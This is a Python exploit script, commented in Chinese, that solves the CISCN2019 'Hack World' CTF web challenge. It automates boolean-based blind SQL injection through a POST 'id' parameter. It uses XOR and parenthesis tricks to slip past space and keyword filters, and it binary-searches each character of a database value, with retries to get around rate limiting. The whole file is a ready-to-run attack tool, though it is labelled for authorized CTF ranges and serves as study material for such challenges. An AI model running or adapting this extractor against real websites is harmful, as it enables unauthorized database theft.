# -*- coding: utf-8 -*-
"""
[CISCN2019 华北赛区 Day2 Web1] Hack World 布尔盲注 EXP

用法：把 URL 改成自己靶机的地址，然后执行  python hack_world_exp.py
仅用于授权 CTF 靶场环境。
"""

import time
import requests

# ============ 配置区 ============
URL = "http://your-node.buuoj.cn:81/index.php"  # TODO: 换成自己的靶机地址
TRUE_MARK = "Hello"      # 条件为真时页面必含的字符串（id=1 的回显）
MAX_LEN = 64             # 最多猜多少位
DELAY = 0.1              # 每次请求间隔，防 429 限流
TIMEOUT = 10             # 单次请求超时（秒）
RETRY = 5                # 网络异常/限流时的重试次数
# ================================

s = requests.Session()   # 复用连接，避免频繁建连导致端口耗尽


def is_true(payload):
    """发送 payload，可靠返回条件真假；限流或网络异常时重试，不误判为假。"""
    for attempt in range(RETRY):
        try:
            r = s.post(URL, data={"id": payload}, timeout=TIMEOUT)
            if r.status_code == 429 or "Too Many Requests" in r.text:
                time.sleep(1.0 * (attempt + 1))
                continue
            return TRUE_MARK in r.text
        except requests.RequestException:
            time.sleep(0.5 * (attempt + 1))
    raise RuntimeError("请求连续失败，请检查 URL、网络或靶机状态")


def ask(condition):
    """用 ^ 把布尔条件映射为 id=1(真) 或 id=0(假)。"""
    return is_true(f"0^({condition})")


def main():
    flag = ""
    print("[*] 开始布尔盲注 ...")

    for pos in range(1, MAX_LEN + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            # 无空格：() 代替空格，^ 代替 and/or
            cond = f"ascii(substr((select(flag)from(flag)),{pos},1))>{mid}"
            if ask(cond):
                lo = mid + 1
            else:
                hi = mid
            time.sleep(DELAY)

        ch = chr(lo)
        # 超出长度时 substr 返回 NULL，条件恒假，区间会收敛到 32（空格）
        if ch == " " or not (32 <= lo <= 126):
            print(f"\n[+] 读取结束，共 {len(flag)} 位")
            break

        flag += ch
        print(f"[+] 第 {pos:2d} 位: {ch}  ->  {flag}", flush=True)

        if ch == "}":
            print("[+] 遇到 '}'，flag 已完整")
            break

    print("\n[+] Final flag:", flag)


if __name__ == "__main__":
    main()
